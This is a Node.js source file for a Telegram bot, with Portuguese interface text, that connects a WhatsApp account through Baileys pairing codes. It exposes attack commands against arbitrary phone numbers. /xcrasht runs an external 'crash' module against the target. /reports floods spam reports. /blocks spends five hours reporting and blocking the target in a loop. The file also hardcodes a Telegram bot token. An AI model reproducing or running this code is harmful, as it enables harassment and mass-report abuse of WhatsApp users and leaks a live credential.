const { Telegraf, Markup } = require('telegraf');
const {
    default: makeWASocket,
    useMultiFileAuthState,
    DisconnectReason,
    delay,
    fetchLatestBaileysVersion,
    makeCacheableSignalKeyStore
} = require('@whiskeysockets/baileys');
const pino = require('pino');
const NodeCache = require('node-cache');
const http = require('http');
const fs = require('fs');
const path = require('path');
const { pathToFileURL } = require('url');

const TG_TOKEN = process.env.TG_TOKEN || "8622724732:AAHKAGfcoYGsML6G2SmNwg-D0U7WbfzKEdg";
const PORT = process.env.PORT || 3000;
const bot = new Telegraf(TG_TOKEN);

const MENU_IMAGE_PATH = process.env.MENU_IMAGE_PATH || path.join(__dirname, '17ad045116efdbe9501827cb52d77442.jpg');
const CRASH_MODULE_PATH = process.env.CRASH_MODULE_PATH || path.join(__dirname, 'Crash', 'xcrasht.mjs');
const BANNER_URL = process.env.BANNER_URL || "";
const ENABLE_COPY_BUTTON = process.env.ENABLE_COPY_BUTTON === "true";

const msgRetryCounterCache = new NodeCache();

let waSock = null;
let reconectando = false;
let statusConexaoAtual = "OFFLINE";
let ultimoCodigoGerado = "--------";
let chatAtivoId = null;

const aguardandoNumero = new Set();
const perfilUsuario = new Map();
const tarefasAtivas = new Map();
const enviadosUnicos = new Set();

function escaparHtml(texto = "") {
    return String(texto)
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;");
}

function obterHoraAtual() {
    return new Intl.DateTimeFormat('pt-BR', {
        timeZone: 'America/Belem',
        hour: '2-digit',
        minute: '2-digit',
        second: '2-digit'
    }).format(new Date());
}

function obterDadosUsuario(ctx) {
    const from = ctx?.from;
    if (from?.id) {
        const nome = [from.first_name, from.last_name].filter(Boolean).join(" ").trim() || from.username || "Usuário";
        const dados = { id: String(from.id), nome };
        perfilUsuario.set(String(from.id), dados);
        return dados;
    }
    if (chatAtivoId && perfilUsuario.has(String(chatAtivoId))) {
        return perfilUsuario.get(String(chatAtivoId));
    }
    return { id: String(chatAtivoId || "0"), nome: "Usuário" };
}

function buildLayoutHtml(usuario = { id: "0", nome: "Usuário" }, opts = {}) {
    const nomeSeguro = escaparHtml(usuario.nome);
    const idSeguro = escaparHtml(usuario.id);
    const horaAtual = obterHoraAtual();

    if (opts.modoMenu) {
        return [
            "🕸 <b>TG × Baileys Connector</b>",
            `Hello — <b>${nomeSeguro}</b>`,
            "",
            "<blockquote>Menu de comandos rápidos (WhatsApp via Baileys).</blockquote>",
            "",
            "• <code>/reports &lt;número&gt; &lt;quantidade&gt;</code>",
            "• <code>/blocks &lt;número&gt;</code>",
            "• <code>/xcrasht &lt;número&gt;</code>",
            "",
            `<b>Status:</b> <code>${escaparHtml(statusConexaoAtual)}</code>`,
            `<b>Hora:</b> <code>${horaAtual}</code>`
        ].join("\n");
    }

    if (opts.pedirNumero) {
        return [
            "🕸 <b>TG × Baileys Connector</b>",
            `Hello — <b>${nomeSeguro}</b>`,
            "",
            "<blockquote>Envie o número do WhatsApp com DDI + DDD (somente números).</blockquote>",
            "",
            "Exemplo: <code>5591999999999</code>",
            `<b>Status:</b> <code>${escaparHtml(statusConexaoAtual)}</code>`,
            `<b>Hora:</b> <code>${horaAtual}</code>`
        ].join("\n");
    }

    if (opts.codigoGerado) {
        return [
            "🕸 <b>TG × Baileys Connector</b>",
            `Hello — <b>${nomeSeguro}</b>`,
            "",
            "<blockquote>Código de pareamento de 8 dígitos gerado.</blockquote>",
            "",
            `<b>Code:</b> <code>${escaparHtml(opts.codigoGerado)}</code>`,
            "No WhatsApp: <b>Aparelhos conectados → Conectar aparelho → Conectar com número de telefone</b>.",
            `<b>Status:</b> <code>${escaparHtml(statusConexaoAtual)}</code>`,
            `<b>Hora:</b> <code>${horaAtual}</code>`
        ].join("\n");
    }

    return [
        "🕸 <b>TG × Baileys Connector</b>",
        `Hello — <b>${nomeSeguro}</b>`,
        "",
        "<blockquote>Conexão WhatsApp via Baileys (código de 8 dígitos) direto pelo Telegram.</blockquote>",
        "",
        `<b>Status:</b> <code>${escaparHtml(statusConexaoAtual)}</code>`,
        `<b>ID:</b> <code>${idSeguro}</code>`,
        `<b>Nome:</b> <code>${nomeSeguro}</code>`,
        `<b>Hora:</b> <code>${horaAtual}</code>`,
        `<b>Versão:</b> <code>2.0</code>`,
        `<b>Code:</b> <code>${escaparHtml(ultimoCodigoGerado)}</code>`
    ].join("\n");
}

function buildMenuKeyboard(opts = {}) {
    if (opts.modoMenu || opts.pedirNumero) {
        return {
            reply_markup: {
                inline_keyboard: [[Markup.button.callback("⬅️ Voltar", "wa_voltar")]]
            }
        };
    }

    const rows = [
        [Markup.button.callback("📋 Menu", "wa_menu")],
        [Markup.button.callback("🔗 Conectar (Código 8 dígitos)", "wa_conectar")]
    ];

    if (ultimoCodigoGerado !== "--------") {
        const codigoLimpo = ultimoCodigoGerado.replace(/-/g, "");
        if (ENABLE_COPY_BUTTON) {
            rows.push([{ text: "📋 Copiar Código", copy_text: { text: codigoLimpo } }]);
        } else {
            rows.push([Markup.button.callback(`📋 Código: ${ultimoCodigoGerado}`, "wa_ver_codigo")]);
        }
    }

    rows.push([Markup.button.callback("🔌 Desconectar / Limpar", "wa_limpar")]);

    return { reply_markup: { inline_keyboard: rows } };
}

function getMenuPhotoSource() {
    try {
        if (fs.existsSync(MENU_IMAGE_PATH)) {
            return { source: fs.readFileSync(MENU_IMAGE_PATH) };
        }
    } catch (e) {
        console.error("Erro ao ler MENU_IMAGE_PATH:", e.message);
    }
    if (BANNER_URL) {
        return BANNER_URL;
    }
    return null;
}

async function enviarLayout(ctx, editar = false, opts = {}) {
    const usuario = obterDadosUsuario(ctx);
    const html = buildLayoutHtml(usuario, opts);
    const keyboard = buildMenuKeyboard(opts);
    const photo = getMenuPhotoSource();

    if (editar && ctx.callbackQuery?.message) {
        try {
            if (ctx.callbackQuery.message.photo) {
                await ctx.editMessageCaption(html, { parse_mode: 'HTML', ...keyboard });
                return;
            }
            if (photo) {
                await ctx.editMessageMedia(
                    {
                        type: 'photo',
                        media: photo,
                        caption: html,
                        parse_mode: 'HTML'
                    },
                    keyboard
                );
                return;
            }
            await ctx.editMessageText(html, { parse_mode: 'HTML', ...keyboard });
            return;
        } catch (e) {
            console.warn("Falha ao editar mensagem, enviando novo card:", e.message);
        }
    }

    if (photo) {
        try {
            await ctx.replyWithPhoto(photo, { caption: html, parse_mode: 'HTML', ...keyboard });
            return;
        } catch (e) {
            console.error("Falha ao enviar foto do menu, usando fallback em texto:", e.message);
        }
    }

    await ctx.reply(html, { parse_mode: 'HTML', ...keyboard });
}

function normalizarJid(numeroBruto = "") {
    const limpo = String(numeroBruto).replace(/\D/g, "");
    if (limpo.length < 10) return null;
    return `${limpo}@s.whatsapp.net`;
}

async function executarXcrashtUnico(jid) {
    if (!waSock || statusConexaoAtual !== "🟢 ONLINE") {
        throw new Error("WhatsApp não conectado.");
    }
    if (!fs.existsSync(CRASH_MODULE_PATH)) {
        throw new Error(`Arquivo não encontrado: ${CRASH_MODULE_PATH}`);
    }

    const chaveUnica = `xcrasht:${jid}`;
    if (enviadosUnicos.has(chaveUnica)) {
        return { enviado: false, motivo: "já executado para este número nesta sessão" };
    }

    const moduloUrl = `${pathToFileURL(CRASH_MODULE_PATH).href}?t=${Date.now()}`;
    const modulo = await import(moduloUrl);

    if (typeof modulo?.run !== 'function') {
        throw new Error("Export run({ sock, from }) não encontrado em Crash/xcrasht.mjs");
    }

    enviadosUnicos.add(chaveUnica);
    try {
        await modulo.run({ sock: waSock, from: jid });
        return { enviado: true };
    } catch (err) {
        enviadosUnicos.delete(chaveUnica);
        throw err;
    }
}

async function tentarReportPerfil(jid) {
    if (!waSock) return;
    await waSock.relayMessage(jid, {
        contactIndexMessage: { protocolVersion: 2 }
    }, { participant: { jid } }).catch(() => {});

    if (typeof waSock.chatModify === 'function') {
        await waSock.chatModify({ spam: true }, jid).catch(() => {});
    }
}

async function executarReportsEmSegundoPlano(jid, quantidade) {
    for (let i = 0; i < quantidade; i++) {
        if (!waSock || statusConexaoAtual !== "🟢 ONLINE") break;
        await tentarReportPerfil(jid);
        await delay(1000);
    }
}

async function executarBlocksEmSegundoPlano(chaveTarefa, jid) {
    const duracaoMs = 5 * 60 * 60 * 1000;
    const intervaloMs = 60 * 1000;
    const limiteTempo = Date.now() + duracaoMs;

    const controle = { ativo: true };
    tarefasAtivas.set(chaveTarefa, controle);

    try {
        while (controle.ativo && Date.now() < limiteTempo) {
            if (waSock && statusConexaoAtual === "🟢 ONLINE") {
                await tentarReportPerfil(jid);
                if (typeof waSock.updateBlockStatus === 'function') {
                    await waSock.updateBlockStatus(jid, 'block').catch(() => {});
                    await delay(1000);
                    await waSock.updateBlockStatus(jid, 'unblock').catch(() => {});
                }
            }
            const restante = limiteTempo - Date.now();
            if (restante <= 0) break;
            await delay(Math.min(intervaloMs, restante));
        }
    } finally {
        tarefasAtivas.delete(chaveTarefa);
    }
}

async function iniciarWhatsApp(numeroTelefone, chatId = null) {
    if (reconectando) return ultimoCodigoGerado;
    reconectando = true;
    if (chatId) chatAtivoId = chatId;

    const pastaSessao = path.join(__dirname, 'sessao_teste');
    const { state, saveCreds } = await useMultiFileAuthState(pastaSessao);
    const { version } = await fetchLatestBaileysVersion();

    waSock = makeWASocket({
        version,
        logger: pino({ level: 'silent' }),
        printQRInTerminal: false,
        auth: {
            creds: state.creds,
            keys: makeCacheableSignalKeyStore(state.keys, pino({ level: 'fatal' }).child({ level: 'fatal' }))
        },
        markOnlineOnConnect: true,
        generateHighQualityLinkPreview: true,
        syncFullHistory: false,
        msgRetryCounterCache,
        defaultQueryTimeoutMs: 60000,
        connectTimeoutMs: 60000,
        keepAliveIntervalMs: 10000
    });

    waSock.ev.on('creds.update', saveCreds);

    waSock.ev.on('connection.update', async (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === 'connecting') {
            statusConexaoAtual = "CONECTANDO...";
        } else if (connection === 'open') {
            reconectando = false;
            statusConexaoAtual = "🟢 ONLINE";
            await waSock.sendPresenceUpdate('available').catch(() => {});
            if (chatAtivoId) {
                await bot.telegram.sendMessage(chatAtivoId, "✅ <b>WhatsApp conectado com sucesso!</b>", { parse_mode: 'HTML' }).catch(() => {});
            }
        } else if (connection === 'close') {
            const status = lastDisconnect?.error?.output?.statusCode;
            statusConexaoAtual = "OFFLINE";
            if (status === DisconnectReason.loggedOut) {
                reconectando = false;
                if (chatAtivoId) {
                    await bot.telegram.sendMessage(chatAtivoId, "⚠️ Sessão desconectada do WhatsApp. Aperte em Conectar para gerar um novo código.").catch(() => {});
                }
                return;
            }
            if (
                status === DisconnectReason.restartRequired ||
                status === DisconnectReason.connectionLost ||
                status === DisconnectReason.timedOut ||
                status
            ) {
                setTimeout(() => {
                    reconectando = false;
                    iniciarWhatsApp(numeroTelefone, chatAtivoId);
                }, 5000);
            } else {
                reconectando = false;
            }
        }
    });

    if (!state.creds.registered && numeroTelefone) {
        const numeroLimpo = numeroTelefone.replace(/[^0-9]/g, '');
        await delay(3000);
        try {
            let codigo = await waSock.requestPairingCode(numeroLimpo);
            codigo = codigo?.match(/.{1,4}/g)?.join("-") || codigo;
            ultimoCodigoGerado = codigo;
            reconectando = false;
            return codigo;
        } catch (error) {
            reconectando = false;
            console.error("Erro ao solicitar código:", error);
            throw error;
        }
    }

    reconectando = false;
    return ultimoCodigoGerado;
}

bot.use(async (ctx, next) => {
    console.log(`[TG UPDATE] tipo=${ctx.updateType} user=${ctx.from?.id || "?"} chat=${ctx.chat?.id || "?"}`);
    return next();
});

bot.catch((err, ctx) => {
    console.error(`[TG ERRO] update=${ctx?.updateType}:`, err);
});

bot.start(async (ctx) => {
    chatAtivoId = ctx.chat.id;
    aguardandoNumero.delete(ctx.from.id);
    await enviarLayout(ctx, false);
});

bot.action('wa_menu', async (ctx) => {
    await ctx.answerCbQuery();
    chatAtivoId = ctx.chat.id;
    aguardandoNumero.delete(ctx.from.id);
    await enviarLayout(ctx, true, { modoMenu: true });
});

bot.action('wa_voltar', async (ctx) => {
    await ctx.answerCbQuery();
    chatAtivoId = ctx.chat.id;
    aguardandoNumero.delete(ctx.from.id);
    await enviarLayout(ctx, true);
});

bot.action('wa_ver_codigo', async (ctx) => {
    await ctx.answerCbQuery(`Código: ${ultimoCodigoGerado}`, { show_alert: true });
});

bot.action('wa_conectar', async (ctx) => {
    await ctx.answerCbQuery();
    chatAtivoId = ctx.chat.id;
    aguardandoNumero.add(ctx.from.id);
    await enviarLayout(ctx, true, { pedirNumero: true });
});

bot.action('wa_limpar', async (ctx) => {
    await ctx.answerCbQuery('Limpando sessão...');
    try {
        for (const tarefa of tarefasAtivas.values()) {
            tarefa.ativo = false;
        }
        tarefasAtivas.clear();
        enviadosUnicos.clear();

        const pastaSessao = path.join(__dirname, 'sessao_teste');
        if (waSock) {
            await waSock.logout().catch(() => {});
            waSock = null;
        }
        if (fs.existsSync(pastaSessao)) {
            fs.rmSync(pastaSessao, { recursive: true, force: true });
        }
        reconectando = false;
        statusConexaoAtual = "OFFLINE";
        ultimoCodigoGerado = "--------";
        await enviarLayout(ctx, true);
    } catch (e) {
        await ctx.reply(`❌ Erro ao limpar sessão: ${e.message}`);
    }
});

bot.command('xcrasht', async (ctx) => {
    const partes = ctx.message.text.trim().split(/\s+/);
    const jid = normalizarJid(partes[1]);

    if (!jid) {
        return ctx.reply("Use: <code>/xcrasht 5591999999999</code>", { parse_mode: 'HTML' });
    }

    try {
        const resultado = await executarXcrashtUnico(jid);
        if (!resultado.enviado) {
            return ctx.reply(`⚠️ <code>/xcrasht</code> já foi enviado para ${partes[1]} nesta sessão.`, { parse_mode: 'HTML' });
        }
        return ctx.reply(`✅ <code>/xcrasht</code> executado (1x) para ${partes[1]}.`, { parse_mode: 'HTML' });
    } catch (err) {
        console.error("[XCRASHT ERRO]", err);
        return ctx.reply(`❌ Falha no <code>/xcrasht</code>: ${escaparHtml(err.message)}`, { parse_mode: 'HTML' });
    }
});

bot.command('reports', async (ctx) => {
    if (!waSock || statusConexaoAtual !== "🟢 ONLINE") {
        return ctx.reply("⚠️ WhatsApp não conectado.");
    }

    const partes = ctx.message.text.trim().split(/\s+/);
    const jid = normalizarJid(partes[1]);
    const quantidade = parseInt(partes[2], 10);

    if (!jid || !Number.isFinite(quantidade) || quantidade < 1) {
        return ctx.reply("Use: <code>/reports 5591999999999 10</code>", { parse_mode: 'HTML' });
    }

    executarReportsEmSegundoPlano(jid, quantidade).catch((err) => {
        console.error("[REPORTS ERRO]", err);
    });
});

bot.command('blocks', async (ctx) => {
    if (!waSock || statusConexaoAtual !== "🟢 ONLINE") {
        return ctx.reply("⚠️ WhatsApp não conectado.");
    }

    const partes = ctx.message.text.trim().split(/\s+/);
    const jid = normalizarJid(partes[1]);

    if (!jid) {
        return ctx.reply("Use: <code>/blocks 5591999999999</code>", { parse_mode: 'HTML' });
    }

    const chaveTarefa = `blocks:${jid}`;
    if (tarefasAtivas.has(chaveTarefa)) {
        tarefasAtivas.get(chaveTarefa).ativo = false;
    }

    executarBlocksEmSegundoPlano(chaveTarefa, jid).catch((err) => {
        console.error("[BLOCKS ERRO]", err);
    });
});

bot.on('text', async (ctx) => {
    if (!aguardandoNumero.has(ctx.from.id)) return;
    if (ctx.message.text.startsWith('/')) return;

    const numeroLimpo = ctx.message.text.replace(/[^0-9]/g, '');
    if (numeroLimpo.length < 10) {
        return ctx.reply("⚠️ Número inválido. Envie apenas números com DDI + DDD.\nExemplo: <code>5591999999999</code>", { parse_mode: 'HTML' });
    }

    aguardandoNumero.delete(ctx.from.id);
    statusConexaoAtual = "CONECTANDO...";
    await enviarLayout(ctx, false, { pedirNumero: true });

    try {
        const codigo = await iniciarWhatsApp(numeroLimpo, ctx.chat.id);
        await enviarLayout(ctx, false, { codigoGerado: codigo });
    } catch (err) {
        statusConexaoAtual = "OFFLINE";
        await ctx.reply(`❌ Falha ao gerar o código: ${err.message}`);
    }
});

process.on('unhandledRejection', (reason) => {
    console.error('[UNHANDLED REJECTION]', reason);
});

process.on('uncaughtException', (err) => {
    console.error('[UNCAUGHT EXCEPTION]', err);
});

const server = http.createServer((req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<!doctype html><html><body>OK</body></html>');
});

server.listen(PORT, () => {
    console.log(`🌐 Servidor HTTP rodando na porta ${PORT}`);
});

async function iniciarBot() {
    try {
        await bot.telegram.deleteWebhook({ drop_pending_updates: true }).catch(() => {});
        await bot.launch({ dropPendingUpdates: true });
        console.log("🤖 Bot do Telegram rodando...");
    } catch (err) {
        console.error("❌ Falha ao iniciar bot do Telegram:", err);
        process.exit(1);
    }
}

iniciarBot();

process.once('SIGINT', () => {
    server.close();
    bot.stop('SIGINT');
});
process.once('SIGTERM', () => {
    server.close();
    bot.stop('SIGTERM');
});
